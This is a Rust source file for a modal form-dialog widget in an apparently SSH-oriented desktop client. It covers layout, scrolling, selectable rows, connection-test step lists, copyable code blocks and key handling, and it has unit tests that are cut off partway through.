//! A form in a modal panel over the dimmed window: a header with the title, a message (prose,
//! or a [`Body`] of prose, code blocks and the hops of a connection), the [`Form`], notes under
//! it in a colour (the matches of a path), the steps of a connection test, and a footer with
//! the form's buttons and the keys that answer it. The application's forms, the engine's
//! questions and its dialogs are all drawn this way, in the one [`frame`](super::frame).
//!
//! Rows to choose from can stand under the notes ([`FormDialog::set_picks`]: the files opened
//! last under a path's field), each standing for a value of the form's as a button does. While a
//! field has the keyboard, Down goes into them and Up back out, Enter chooses the row the keys
//! are on, and a click chooses one from anywhere.
//!
//! A dialog is a form dialog whose form has buttons and no fields ([`FormDialog::message`]):
//! a confirmation, or a notice such as a changed host key. It differs from a form in two ways
//! only. A click outside it cancels it, where a form is not thrown away by a stray click, as
//! nothing typed is lost. And the run key answers nothing, as a key pressed out of habit must
//! not answer a question the user has not read.
//!
//! The close button in the header cancels, as Esc does. The Copy buttons of the message are
//! Tab stops before the form's own; Enter or Space there copies. Keys go to the form first;
//! Ctrl+C that it leaves copies the first code block, and Up and Down go through the rows of a
//! command longer than its box, as the wheel over it does.
//!
//! What is between the header and the footer scrolls when the window is too short for all of
//! it (a connection form with a test's steps under it): with the wheel, a touchpad or the bar
//! at its right, the header and the footer staying. What changes scrolls into view by itself:
//! the field or button the keyboard goes to or types in, a new message, and the steps of a test
//! as they come, the field with the keyboard last, so it stays in view. It jumps there rather
//! than glides, as the panels do not animate. While a choice's options are open the content
//! stays still under them: every input goes to them (a press on the bar or anywhere outside
//! them closes them and does nothing else), and what changed meanwhile comes into view once
//! they close. A save or test refused for a field gives that field the keyboard
//! ([`FormDialog::focus_first_error`]), so it comes into view as well.

use super::dialog::{Body, Header, is_copy_key, wrap};
use super::form::{Form, FormAction};
use super::frame::{self, Frame, fit_width};
use super::overlay::Overlay;
use super::scroll::ScrollView;
use super::{Host, Input, Reply, Ui, dot};
use crate::canvas::{Canvas, Rect};
use crate::icons::{self, Icon};
use crate::metrics::{
    BLOCK_GAP, GAP, GROUP_GAP, ICON_SIZE, LABEL_GAP, LINE_GAP, MENU_RADIUS, MENU_ROW, PANE_PAD, PANEL_WIDTH, ROW_RADIUS, SMALL_LINE_GAP, TEXT_INSET,
};
use crate::text::Face;
use crate::window::{Key, MouseButton, NamedKey};

/// A line under the form, in a colour.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct Note {
    pub text: String,
    pub color: NoteColor,
}

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum NoteColor {
    Dim,
    Good,
    Bad,
    Plain,
}

/// A row to choose under the form.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct Pick<B> {
    pub text: String,
    /// After the text, dim: the folder of a file.
    pub detail: String,
    /// What choosing it hands back, as a button's press does ([`FormAction::Pressed`]).
    pub value: B,
}

/// The rows to choose from, and which of them the keys and the pointer are on.
struct Picks<B> {
    title: String,
    rows: Vec<Pick<B>>,
    /// The row Up and Down went to; `None` while they are in the form.
    lit: Option<usize>,
    hover: Option<usize>,
    /// Where each row lies in the content, top and bottom, as last laid out.
    spans: Vec<(i32, i32)>,
}

/// The step list's sizes, logical: the room above and under its rows (at its sides it is a
/// pane's padding), between two steps, from a step's left to its label, a running or waiting
/// step's dot, and the least room between a label and its state's word at the right.
const STEPS_PAD_Y: f32 = 10.0;
const STEP_GAP: f32 = 6.0;
const STEP_INDENT: f32 = 20.0;
const STEP_DOT: f32 = 8.0;
const WORD_GAP: f32 = 12.0;

/// How far past the fields their focus rings reach, logical: the fields' clip keeps it.
const RING_ROOM: f32 = 4.0;

/// A step of something the form runs (the stages of a connection test), as the step list
/// above the footer shows it.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct Step {
    pub label: String,
    pub state: StepState,
    /// What it came to, under it: why it failed, what it connected to.
    pub detail: Option<String>,
}

#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum StepState {
    Passed,
    /// Under way.
    Running,
    Failed,
    /// Not reached: an earlier step failed, or it has not started.
    NotReached,
}

impl StepState {
    /// What the step list says at the right of the step.
    fn word(self) -> &'static str {
        match self {
            StepState::Passed => "ok",
            StepState::Running => "running…",
            StepState::Failed => "failed",
            StepState::NotReached => "not reached",
        }
    }
}

/// A form in a modal panel; its buttons stand for values of `B`.
pub struct FormDialog<B> {
    pub title: String,
    /// After the title, in the small face (whose question it is).
    pub subtitle: String,
    pub message: String,
    /// A message with code blocks, drawn after `message` when there is one.
    pub body: Body,
    pub form: Form<B>,
    pub notes: Vec<Note>,
    /// Rows to choose from, under the notes.
    picks: Picks<B>,
    /// The steps of a test; in an error box when one failed.
    pub steps: Vec<Step>,
    /// The keys the footer names at its left: a key and what it does.
    pub keys: Vec<(String, String)>,
    /// Logical width; more when the body's code asks for it.
    pub width: f32,
    /// A danger dialog (a host key that changed): the error icon before the title, and the
    /// panel's border in the error colour.
    pub danger: bool,
    /// A dialog rather than a form (see the module's header).
    dialog: bool,
    header: Header,
    /// The panel as of the last draw.
    frame: Frame,
    /// What is between the header and the footer, scrolled when it does not fit; its view is
    /// where it shows.
    scroll: ScrollView,
    /// The content's top in the window, as of the last draw.
    origin: i32,
    /// Where the parts of the content lie in it, as last laid out.
    spans: Spans,
    /// The keyboard's place scrolls into view at the next draw: a key or a press came.
    reveal_focus: bool,
    /// A choice menu just opened: scroll its field into view once and re-anchor its menu.
    reveal_choice: bool,
    /// The message and the steps as last drawn: each scrolls into view when it changes.
    shown_message: String,
    shown_steps: Vec<Step>,
}

/// Where parts of a form dialog's content lie, from the content's top.
#[derive(Clone, Copy, Debug, Default)]
struct Spans {
    /// The bottom of the message and the body; 0 without them.
    head: i32,
    /// The top of the fields.
    form: i32,
    /// The top and bottom of the steps, the box of a failed one included.
    steps: (i32, i32),
}

impl<B: Copy> FormDialog<B> {
    pub fn new(title: &str, message: &str, form: Form<B>) -> FormDialog<B> {
        FormDialog {
            title: title.into(),
            subtitle: String::new(),
            message: message.into(),
            body: Body::default(),
            form,
            notes: Vec::new(),
            picks: Picks { title: String::new(), rows: Vec::new(), lit: None, hover: None, spans: Vec::new() },
            steps: Vec::new(),
            keys: Vec::new(),
            width: PANEL_WIDTH,
            danger: false,
            dialog: false,
            header: Header::default(),
            frame: Frame::default(),
            scroll: {
                let mut s = ScrollView::new(true, false);
                s.set_glide(false);
                s
            },
            origin: 0,
            spans: Spans::default(),
            reveal_focus: false,
            reveal_choice: false,
            shown_message: String::new(),
            shown_steps: Vec::new(),
        }
    }

    /// A dialog: `body` over the buttons of `form`, which has no fields. The focus starts on
    /// the form's default button, unless the form was told another ([`Form::focus_button`]).
    pub fn message(title: &str, body: Body, mut form: Form<B>) -> FormDialog<B> {
        form.start_on_default();
        FormDialog { body, dialog: true, ..FormDialog::new(title, "", form) }
    }

    /// The panel as of the last draw.
    pub fn rect(&self) -> Rect {
        self.frame.panel
    }

    /// The label of the button with the focus, if a button has it.
    pub fn focused_button(&self) -> Option<&str> {
        self.form.focused_button()
    }

    /// Where the content between the header and the footer shows, as of the last draw.
    pub fn view(&self) -> Rect {
        self.scroll.view()
    }

    /// How far the content is scrolled down, in pixels.
    pub fn scrolled(&self) -> i32 {
        self.scroll.offset().1 as i32
    }

    /// The steps as of the last draw, also where they are scrolled out of
    /// [`FormDialog::view`].
    pub fn steps_rect(&self) -> Rect {
        let (top, bottom) = self.spans.steps;
        let view = self.scroll.view();
        Rect::new(view.x, self.origin + top, view.w, bottom - top)
    }

    /// The header's close button as of the last draw, for tests.
    pub fn close_rect(&self) -> Rect {
        self.header.close_rect()
    }

    pub fn set_focused(&mut self, host: &mut dyn Host, focused: bool) {
        self.form.set_outer(self.body.codes().len());
        self.form.set_focused(host, focused);
        self.reveal_focus |= focused;
    }

    /// Shows `rows` to choose from under the form, `title` over them; none takes them away. The
    /// keys start in the form again.
    pub fn set_picks(&mut self, title: &str, rows: Vec<Pick<B>>) {
        self.picks = Picks { title: title.into(), rows, lit: None, hover: None, spans: Vec::new() };
    }

    /// The rows to choose from that show.
    pub fn picks(&self) -> &[Pick<B>] {
        &self.picks.rows
    }

    /// The row the keys are on, if they are on one.
    pub fn lit_pick(&self) -> Option<usize> {
        self.picks.lit.filter(|_| self.form.focused_field().is_some())
    }

    /// Row `i`'s place in the window, as of the last draw, also where it is scrolled out of
    /// [`FormDialog::view`].
    pub fn pick_rect(&self, i: usize) -> Option<Rect> {
        let &(top, bottom) = self.picks.spans.get(i)?;
        let view = self.scroll.view();
        let x = self.frame.x;
        Some(Rect::new(x, self.origin + top, (view.right() - x).min(self.frame.w), bottom - top))
    }

    /// The row that shows at (x, y).
    fn pick_at(&self, x: f64, y: f64) -> Option<usize> {
        self.scroll.view().contains(x, y).then(|| (0..self.picks.rows.len()).find(|&i| self.pick_rect(i).is_some_and(|r| r.contains(x, y))))?
    }

    /// Up or Down (`down`) that the form left: the row the keys are on next. Up from the first
    /// goes back into the form. Whether anything changed.
    fn step_pick(&mut self, down: bool) -> bool {
        let last = self.picks.rows.len().checked_sub(1);
        let to = match (self.lit_pick(), down) {
            (None, true) => last.map(|_| 0),
            (Some(i), true) => last.map(|l| (i + 1).min(l)),
            (Some(i), false) => i.checked_sub(1),
            (None, false) => None,
        };
        std::mem::replace(&mut self.picks.lit, to) != to
    }

    /// Gives the keyboard to the first field with an error under it, which the next draw
    /// scrolls into view: a save or a test refused for a field shows the field, wherever the
    /// content was scrolled to and whichever button was pressed. Whether a field has an error.
    pub fn focus_first_error(&mut self, host: &mut dyn Host) -> bool {
        let Some(i) = self.form.first_error() else { return false };
        self.set_focused(host, true);
        self.form.focus_field(host, i);
        true
    }

    /// The top and bottom of what has the keyboard, in the content: a field or a button beside
    /// one as the last layout put it, or a Copy button of the message as the last draw did.
    /// `None` on a button of the footer, which always shows.
    fn focus_span(&self) -> Option<(i32, i32)> {
        if let Some(i) = self.lit_pick() {
            return self.picks.spans.get(i).copied();
        }
        match self.form.focused_outer() {
            Some(k) => {
                let i = *self.body.codes().get(k)?;
                let (r, _) = self.body.copy_buttons().iter().find(|(_, j)| *j == i)?;
                Some((r.y - self.origin, r.bottom() - self.origin))
            }
            None => self.form.focus_span().map(|(top, bottom)| (top + self.spans.form, bottom + self.spans.form)),
        }
    }

    /// Scrolls what changed since the last draw into view (see the module's header): a new
    /// message, the steps, and then the keyboard's place, after a key or a press or when one of
    /// those moved the content. Not while a choice's options are open, which stay where they
    /// opened: what changed meanwhile comes into view once they close.
    fn reveal(&mut self, ui: &Ui) -> bool {
        let opening_choice = std::mem::take(&mut self.reveal_choice);
        if self.form.choice_open() {
            if opening_choice && let Some((top, bottom)) = self.focus_span() {
                let ring = ui.px(RING_ROOM);
                self.scroll.reveal(None, Some((i64::from(top - ring), i64::from(bottom + ring))), false, ui.now);
                return true;
            }
            return false;
        }
        let now = ui.now;
        let mut focus = std::mem::take(&mut self.reveal_focus);
        if self.message != self.shown_message {
            self.shown_message.clone_from(&self.message);
            if !self.message.is_empty() {
                self.scroll.reveal(None, Some((0, i64::from(self.spans.head))), false, now);
                focus = true;
            }
        }
        if self.steps != self.shown_steps {
            self.shown_steps.clone_from(&self.steps);
            if !self.steps.is_empty() {
                // On to the content's end: the steps are last, and the room under them shows.
                self.scroll.reveal(None, Some((i64::from(self.spans.steps.0), self.scroll.content().1)), false, now);
                focus = true;
            }
        }
        if focus && let Some((top, bottom)) = self.focus_span() {
            let ring = ui.px(RING_ROOM);
            self.scroll.reveal(None, Some((i64::from(top - ring), i64::from(bottom + ring))), false, now);
        }
        false
    }

    /// Lays the steps out from (x, y), `w` wide, drawing them when there is a canvas: in an
    /// error box when one failed, else on the panel. The height they take, the box's padding
    /// included.
    fn lay_steps(&self, mut c: Option<&mut Canvas>, ui: &mut Ui, (x0, y0, w0): (i32, i32, i32)) -> i32 {
        let t = ui.theme;
        if let Some(c) = c.as_deref_mut()
            && self.steps.iter().any(|s| s.state == StepState::Failed)
        {
            let h = self.lay_steps(None, ui, (x0, y0, w0));
            let r = Rect::new(x0, y0, w0, h);
            let rad = MENU_RADIUS * ui.scale;
            c.round_rect(r, rad, t.error_border);
            c.round_rect(r.inset(1, 1), rad - 1.0, t.error_box);
        }
        let (pad_x, pad_y) = (ui.px(PANE_PAD), ui.px(STEPS_PAD_Y));
        let x = x0 + pad_x;
        let w = w0 - 2 * pad_x;
        let row_h = ui.line_h(Face::Sans);
        let detail_h = ui.line_h(Face::MonoSmall) + ui.px(SMALL_LINE_GAP);
        let mut y = y0 + pad_y;
        for (k, s) in self.steps.iter().enumerate() {
            if k > 0 {
                y += ui.px(STEP_GAP);
            }
            let lx = x + ui.px(STEP_INDENT);
            if let Some(c) = c.as_deref_mut() {
                let row = Rect::new(x, y, w, row_h);
                // A step's mark is an icon's size.
                let m = ui.px(ICON_SIZE);
                let mark = Rect::new(x, y + (row_h - m) / 2, m, m);
                let dot_x = mark.x + ui.px((ICON_SIZE - STEP_DOT) / 2.0);
                match s.state {
                    StepState::Passed => icons::draw(c, ui, Icon::Check, mark, t.ok),
                    StepState::Failed => icons::draw(c, ui, Icon::Close, mark, t.error),
                    StepState::Running => {
                        dot(c, ui, mark, dot_x, STEP_DOT, t.accent, true);
                    }
                    StepState::NotReached => {
                        dot(c, ui, mark, dot_x, STEP_DOT, t.fg_faint, false);
                    }
                }
                let (face, color, word_color) = match s.state {
                    StepState::Failed => (Face::Bold, t.fg, t.error),
                    StepState::NotReached => (Face::Small, t.fg_faint, t.fg_faint),
                    StepState::Passed => (Face::Sans, t.fg, t.ok),
                    StepState::Running => (Face::Sans, t.fg, t.fg_muted),
                };
                let word = s.state.word();
                let ww = ui.text.measure(word, Face::Tiny).ceil() as i32;
                ui.text.draw(c, (row.right() - ww, ui.text_y(row, Face::Tiny)), word, Face::Tiny, word_color, ww + 1);
                ui.text.draw(c, (lx, ui.text_y(row, face)), &s.label, face, color, (row.right() - ww - ui.px(WORD_GAP) - lx).max(0));
            }
            y += row_h;
            if let Some(d) = &s.detail {
                y += ui.px(STEP_GAP);
                for l in wrap(ui.text, d, Face::MonoSmall, w - ui.px(STEP_INDENT)) {
                    if let Some(c) = c.as_deref_mut() {
                        ui.text.draw(c, (lx, y), &l, Face::MonoSmall, t.fg_muted, w - ui.px(STEP_INDENT));
                    }
                    y += detail_h;
                }
                y -= ui.px(SMALL_LINE_GAP);
            }
        }
        y + pad_y - y0
    }

    /// Lays the rows to choose from out from (x, `y`), `w` wide, under their title, drawing
    /// them when there is a canvas; the height they take. `top` is where the content starts.
    fn lay_picks(&mut self, mut c: Option<&mut Canvas>, ui: &mut Ui, (x, y0): (i32, i32), w: i32, top: i32) -> i32 {
        let t = ui.theme;
        let lit = self.lit_pick();
        let mut y = y0;
        if let Some(c) = c.as_deref_mut() {
            ui.text.draw(c, (x, y), &self.picks.title, Face::Small, t.fg_muted, w);
        }
        y += ui.line_h(Face::Small) + ui.px(LABEL_GAP);
        let (row_h, pad, gap) = (MENU_ROW.height(ui), ui.px(TEXT_INSET), ui.px(GAP));
        self.picks.spans.clear();
        for (i, p) in self.picks.rows.iter().enumerate() {
            self.picks.spans.push((y - top, y - top + row_h));
            if let Some(c) = c.as_deref_mut() {
                let r = Rect::new(x, y, w, row_h);
                let lit = lit == Some(i);
                if lit || self.picks.hover == Some(i) {
                    c.round_rect(r, ROW_RADIUS * ui.scale, if lit { t.sel } else { t.hover });
                }
                let room = w - 2 * pad;
                // The text whole if it fits; the detail gets what it leaves. Either is cut in
                // its middle, as a path's start and end say more than what is between them.
                let text = ui.text.fit_middle(&p.text, Face::Sans, room).into_owned();
                let text_w = ui.text.draw(c, (x + pad, ui.text_y(r, Face::Sans)), &text, Face::Sans, t.fg, room);
                let left = room - text_w - gap;
                if left > 0 && !p.detail.is_empty() {
                    let detail = ui.text.fit_middle(&p.detail, Face::Small, left).into_owned();
                    let color = if lit { t.fg_muted } else { t.fg_faint };
                    ui.text.draw(c, (x + pad + text_w + gap, ui.text_y(r, Face::Small)), &detail, Face::Small, color, left);
                }
            }
            y += row_h;
        }
        y - y0
    }

    /// Lays out what is between the header and the footer from (x, y), `w` wide, drawing it
    /// when there is a canvas; the height it takes, without the room above the footer.
    /// Measuring and drawing are this one walk, so they cannot disagree.
    fn lay(&mut self, mut c: Option<&mut Canvas>, ui: &mut Ui, (x, y0): (i32, i32), w: i32) -> i32 {
        let t = ui.theme;
        let lh = ui.line_h(Face::Sans) + ui.px(LINE_GAP);
        let gap = ui.px(BLOCK_GAP);
        self.spans = Spans::default();
        let mut y = y0 + ui.px(GROUP_GAP);
        // The message and the body, a gap between them, and room before the form's fields when
        // it has any. A form of buttons only (a dialog, a question such as an unknown host key)
        // spaces as a dialog does.
        let mut head = false;
        if !self.message.is_empty() {
            for l in wrap(ui.text, &self.message, Face::Sans, w) {
                if let Some(c) = c.as_deref_mut() {
                    ui.text.draw(c, (x, y), &l, Face::Sans, t.fg, w);
                }
                y += lh;
            }
            y -= ui.px(LINE_GAP);
            head = true;
        }
        if !self.body.is_empty() {
            if head {
                y += gap;
            }
            y += self.body.lay(c.as_deref_mut(), ui, (x, y), w);
            head = true;
        }
        if head {
            self.spans.head = y - y0;
            if self.form.has_fields() {
                y += ui.px(GROUP_GAP);
            }
        }
        self.spans.form = y - y0;
        let form_h = self.form.fields_height(ui, w);
        let form_r = Rect::new(x, y, w, form_h);
        y += form_h;
        if !self.notes.is_empty() {
            y += gap;
            for n in &self.notes {
                let color = match n.color {
                    NoteColor::Dim => t.fg_muted,
                    NoteColor::Good => t.ok,
                    NoteColor::Bad => t.error,
                    NoteColor::Plain => t.fg,
                };
                for l in wrap(ui.text, &n.text, Face::Sans, w) {
                    if let Some(c) = c.as_deref_mut() {
                        ui.text.draw(c, (x, y), &l, Face::Sans, color, w);
                    }
                    y += lh;
                }
            }
            y -= ui.px(LINE_GAP);
        }
        if !self.picks.rows.is_empty() {
            y += gap;
            y += self.lay_picks(c.as_deref_mut(), ui, (x, y), w, y0);
        }
        if !self.steps.is_empty() {
            y += ui.px(GROUP_GAP);
            let top = y - y0;
            y += self.lay_steps(c.as_deref_mut(), ui, (x, y, w));
            self.spans.steps = (top, y - y0);
        }
        // The fields last, so a focus ring is not drawn over.
        if let Some(c) = c {
            let fields_clip = c.narrow_clip(form_r.inset(-ui.px(RING_ROOM), -ui.px(RING_ROOM)));
            self.form.draw_fields(c, ui, form_r);
            c.set_clip(fields_clip);
        }
        y - y0
    }

    pub fn draw(&mut self, c: &mut Canvas, ui: &mut Ui, window: Rect) {
        let codes = self.body.codes();
        self.form.set_outer(codes.len());
        self.body.focus = self.form.focused_outer().and_then(|k| codes.get(k).copied());
        let pad = frame::pad(ui);
        let wanted = self.body.panel_width(ui, self.width, pad);
        let w = fit_width(ui, window, wanted);
        let text_w = w - 2 * pad;
        let header_h = Header::height(ui, &self.title, w, self.danger);
        // The content as tall as it is: the frame keeps the panel inside the window, and what
        // does not fit scrolls.
        let content_h = self.lay(None, ui, (0, 0), text_w) + ui.px(GROUP_GAP);
        let f = Frame::place(ui, window, w, header_h + content_h);
        self.frame = f;
        let top = f.panel.y + header_h;
        let view = f.content(top);
        self.scroll.layout(view, view, (0, i64::from(content_h)), ui.scale);
        let reanchor = self.reveal(ui);
        self.origin = top - self.scrolled();
        self.form.set_view(Some(view));
        let was = c.narrow_clip(window);
        f.draw(c, ui, window, self.danger);
        let inner = c.narrow_clip(f.panel.inset(1, 1));
        self.header.draw(c, ui, f.panel, &self.title, &self.subtitle, self.danger);
        let body_clip = c.narrow_clip(view);
        self.lay(Some(c), ui, (f.x, self.origin), text_w);
        self.scroll.draw_bars(c, ui.theme);
        c.set_clip(body_clip);

        let keys_x = f.x + self.form.left_buttons_width(ui);
        let buttons_x = f.footer.right() - self.form.right_buttons_width(ui);
        f.draw_keys(c, ui, keys_x, buttons_x, &self.keys);
        self.form.draw_buttons(c, ui, f.footer, |_| true);
        c.set_clip(inner);
        if reanchor {
            self.form.reanchor_menu();
        }
        self.form.draw_menu(c, ui);
        c.set_clip(was);
    }

    pub fn handle(&mut self, ui: &mut Ui, host: &mut dyn Host, input: &Input) -> Reply<FormAction<B>> {
        let codes = self.body.codes();
        self.form.set_outer(codes.len());
        let view = self.scroll.view();
        if matches!(input, Input::Key(_) | Input::Ime(_)) {
            self.reveal_focus = true;
        }
        // A choice's open options take everything, before the bar, the header and the body: a
        // press outside them closes them and does nothing else, so the content never moves
        // from under them while they are open.
        if self.form.choice_open() {
            return self.form.handle(ui, host, input);
        }
        match input {
            Input::Press { x, y, button, .. } if !self.frame.panel.contains(*x, *y) => {
                if self.dialog && *button == MouseButton::Left {
                    Reply::Action(FormAction::Cancel)
                } else {
                    Reply::Handled
                }
            }
            Input::Press { x, y, button: MouseButton::Left, .. } if self.header.on_close(*x, *y) => Reply::Action(FormAction::Cancel),
            // The scrollbar: its thumb is grabbed, a press beside it goes a page.
            Input::Press { x, y, button: MouseButton::Left, .. } if self.scroll.press(*x, *y, (0, i64::from(view.h)), ui.now) => Reply::Redraw,
            // A Copy button beside a fingerprint, where it shows.
            Input::Press { x, y, button: MouseButton::Left, .. } if view.contains(*x, *y) && self.body.press(host, *x, *y) => Reply::Redraw,
            // A row to choose, by a click, or by Enter while the keys are on it.
            Input::Press { x, y, button: MouseButton::Left, .. } if let Some(i) = self.pick_at(*x, *y) => {
                Reply::Action(FormAction::Pressed(self.picks.rows[i].value))
            }
            Input::Key(k)
                if k.key == Key::Named(NamedKey::Enter)
                    && k.mods.is_empty()
                    && let Some(p) = self.lit_pick().and_then(|i| self.picks.rows.get(i)) =>
            {
                Reply::Action(FormAction::Pressed(p.value))
            }
            Input::PointerMove { x, y } => {
                let (bx, by) = if view.contains(*x, *y) { (*x, *y) } else { (-1.0, -1.0) };
                let row = self.pick_at(*x, *y);
                let rows = std::mem::replace(&mut self.picks.hover, row) != row;
                let mine = self.body.pointer_move(bx, by) | self.header.pointer_move(*x, *y) | self.scroll.drag(*x, *y) | rows;
                match self.form.handle(ui, host, input) {
                    Reply::Ignored | Reply::Handled if mine => Reply::Redraw,
                    r => r,
                }
            }
            Input::Release { .. } if self.scroll.release() => Reply::Redraw,
            Input::PointerLeft => {
                let left = self.scroll.leave() | self.picks.hover.take().is_some();
                match self.form.handle(ui, host, input) {
                    Reply::Ignored | Reply::Handled if left => Reply::Redraw,
                    r => r,
                }
            }
            Input::Key(k) if self.dialog && k.key == Key::Named(NamedKey::Enter) && k.mods.control_key() => Reply::Handled,
            // Enter or Space on a Copy button copies its block.
            Input::Key(k)
                if matches!(k.key, Key::Named(NamedKey::Enter | NamedKey::Space))
                    && let Some(i) = self.form.focused_outer().and_then(|o| codes.get(o)) =>
            {
                self.body.copy(host, *i);
                Reply::Redraw
            }
            _ => match self.form.handle(ui, host, input) {
                Reply::Ignored => match input {
                    // Ctrl+C the form left: the first code block, if there is one.
                    Input::Key(k) if is_copy_key(k) && !self.body.is_empty() => Reply::changed(self.body.copy_first(host)),
                    Input::Key(k)
                        if matches!(k.key, Key::Named(NamedKey::ArrowUp | NamedKey::ArrowDown))
                            && k.mods.is_empty()
                            && self.form.focused_field().is_some()
                            && !self.picks.rows.is_empty() =>
                    {
                        Reply::changed(self.step_pick(k.key == Key::Named(NamedKey::ArrowDown)))
                    }
                    // Up and Down go through a command of more rows than show.
                    Input::Key(k) if matches!(k.key, Key::Named(NamedKey::ArrowUp | NamedKey::ArrowDown)) && k.mods.is_empty() => {
                        Reply::changed(self.body.step(k.key == Key::Named(NamedKey::ArrowDown), ui.now))
                    }
                    // The wheel the form left (no choice is open) scrolls such a command under the
                    // pointer to its end, else the content.
                    Input::WheelLines { y, .. } if self.body.wheel(*y, ui.now) => Reply::Redraw,
                    Input::WheelPixels { y, .. } if self.body.wheel_pixels(ui, *y) => Reply::Redraw,
                    Input::WheelLines { y, .. } => Reply::changed(self.scroll.wheel(0.0, *y, false, ui.line_h(Face::Sans), ui.now)),
                    Input::WheelPixels { y, .. } => Reply::changed(self.scroll.wheel_pixels(0.0, *y)),
                    // A modal panel takes everything.
                    _ => Reply::Handled,
                },
                // A press the form took: on a field half in view, the field shows whole.
                // A newly opened choice scrolls into view once and re-anchors its menu.
                r => {
                    self.reveal_focus |= matches!(input, Input::Press { .. });
                    if self.form.choice_open() {
                        self.reveal_choice = true;
                    }
                    r
                }
            },
        }
    }
}

impl<B: Copy> Overlay for FormDialog<B> {
    fn set_focused(&mut self, host: &mut dyn Host, focused: bool) {
        FormDialog::set_focused(self, host, focused);
    }

    fn draw(&mut self, c: &mut Canvas, ui: &mut Ui, window: Rect) {
        FormDialog::draw(self, c, ui, window);
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::text::Text;
    use crate::theme::Theme;
    use crate::widgets::ButtonKind;
    use crate::widgets::MemoryHost;
    use crate::widgets::dialog::Block;
    use crate::window::ModifiersState;
    use std::time::Instant;

    const NONE: ModifiersState = ModifiersState::empty();

    /// Code blocks: the dialog grows wider so they fit whole on their lines, up to a limit, and
    /// their Copy buttons put the whole text on the clipboard, by click, by Tab and Enter, or by
    /// Ctrl+C for the first one. A fingerprint is copied as it is, not in its groups. The close
    /// button and a click outside cancel a dialog; the run key answers nothing.
    #[test]
    fn code_blocks_fit_and_copy() {
        let (Some(mut text), theme, mut host) = (Text::for_test(14.0), Theme::default(), MemoryHost::default()) else { return };
        let mut ui = Ui { text: &mut text, theme: &theme, scale: 1.0, now: Instant::now(), glide: true };
        let fp = "SHA256:p2QAMXNIC1TJYWeIOttrVc98/R1BUFWu3/LiyKgUfQM";
        let cmd = "ssh-keygen -R 'jump.acme.example' -f /home/andreas/.ssh/known_hosts";
        let blocks = vec![
            Block::Text("The key has changed.".into()),
            Block::Fingerprint { label: "Presented now".into(), chip: Some("changed".into()), text: fp.into() },
            Block::Text("Remove the old entry:".into()),
            Block::Code(cmd.into()),
        ];
        let mut form = Form::new();
        form.add_button("Close", ButtonKind::Normal, 'x');
        let mut d = FormDialog::message("The SSH host key has changed", Body::new(blocks), form);
        d.danger = true;
        d.set_focused(&mut host, true);
        assert_eq!(d.focused_button(), Some("Close"));
        let mut buf = vec![0u32; 1000 * 600];
        let mut c = Canvas::new(&mut buf, 1000, 600);
        d.draw(&mut c, &mut ui, Rect::new(0, 0, 1000, 600));
        assert!(d.rect().w > 520, "wider for the command: {}", d.rect().w);
        let room = d.rect().w - 2 * frame::pad(&ui);
        let copy_w = d.body.copy_buttons()[1].0.w;
        let cmd_w = ui.text.measure(cmd, Face::Mono);
        assert!(cmd_w + 2.0 * crate::metrics::TEXT_INSET + crate::metrics::GAP + copy_w as f32 <= room as f32, "the command fits whole");
        // In a narrow window the panel stays inside it.
        let mut small = vec![0u32; 500 * 600];
        let mut cs = Canvas::new(&mut small, 500, 600);
        d.draw(&mut cs, &mut ui, Rect::new(0, 0, 500, 600));
        assert!(d.rect().w <= 476);
        d.draw(&mut c, &mut ui, Rect::new(0, 0, 1000, 600));
        let (r, i) = d.body.copy_buttons()[1];
        assert_eq!(i, 3);
        let at = (r.x as f64 + 4.0, r.y as f64 + 4.0);
        assert_eq!(d.handle(&mut ui, &mut host, &Input::Press { x: at.0, y: at.1, button: MouseButton::Left, clicks: 1, mods: NONE }), Reply::Redraw);
        assert_eq!(host.clipboard.as_deref(), Some(cmd));
        assert_eq!(d.handle(&mut ui, &mut host, &Input::chord("c", ModifiersState::CONTROL)), Reply::Redraw);
        assert_eq!(host.clipboard.as_deref(), Some(fp));
        // Tab goes through the Copy buttons before the buttons; Enter there copies, not closes.
        host.clipboard = None;
        d.handle(&mut ui, &mut host, &Input::named(NamedKey::Tab, NONE));
        d.handle(&mut ui, &mut host, &Input::named(NamedKey::Tab, NONE));
        assert_eq!(d.focused_button(), None);
        assert_eq!(d.handle(&mut ui, &mut host, &Input::named(NamedKey::Enter, NONE)), Reply::Redraw);
        assert_eq!(host.clipboard.as_deref(), Some(cmd));
        d.handle(&mut ui, &mut host, &Input::named(NamedKey::Tab, NONE));
        assert_eq!(d.handle(&mut ui, &mut host, &Input::named(NamedKey::Enter, ModifiersState::CONTROL)), Reply::Handled, "the run key answers nothing");
        assert_eq!(d.handle(&mut ui, &mut host, &Input::named(NamedKey::Enter, NONE)), Reply::Action(FormAction::Pressed('x')));
        // The close button cancels, and so does a click outside.
        let close = d.close_rect();
        let on_close = Input::Press { x: close.x as f64 + 4.0, y: close.y as f64 + 4.0, button: MouseButton::Left, clicks: 1, mods: NONE };
        assert_eq!(d.handle(&mut ui, &mut host, &on_close), Reply::Action(FormAction::Cancel));
        let outside = Input::Press { x: 2.0, y: 2.0, button: MouseButton::Left, clicks: 1, mods: NONE };
        assert_eq!(d.handle(&mut ui, &mut host, &outside), Reply::Action(FormAction::Cancel));
    }

    /// A command longer than the widest panel wraps instead of being cut, and one of more rows
    /// than show scrolls to its last with Down, the wheel or a touchpad over it, so all of it can
    /// be read before a button is pressed. Its Copy button stays, and copies it whole.
    #[test]
    fn a_long_command_can_be_read_to_its_end() {
        use crate::widgets::code_box::CODE_LINES;
        let (Some(mut text), theme, mut host) = (Text::for_test(14.0), Theme::default(), MemoryHost::default()) else { return };
        let mut ui = Ui { text: &mut text, theme: &theme, scale: 1.0, now: Instant::now(), glide: true };
        let mut buf = vec![0u32; 1000 * 800];
        let mut c = Canvas::new(&mut buf, 1000, 800);
        let window = Rect::new(0, 0, 1000, 800);
        let dialog = |cmd: &str| {
            let mut form = Form::new();
            form.add_button("Don't run", ButtonKind::Normal, 'n');
            FormDialog::message("Script", Body::new(vec![Block::Text("It runs:".into()), Block::Code(cmd.into())]), form)
        };
        let mut short = dialog("vpn up");
        short.draw(&mut c, &mut ui, window);
        assert_eq!(short.body.code_rows(1), Some((0, 1)));
        let mut wrapped = dialog(&format!("vpn up --rule {}", "x".repeat(200)));
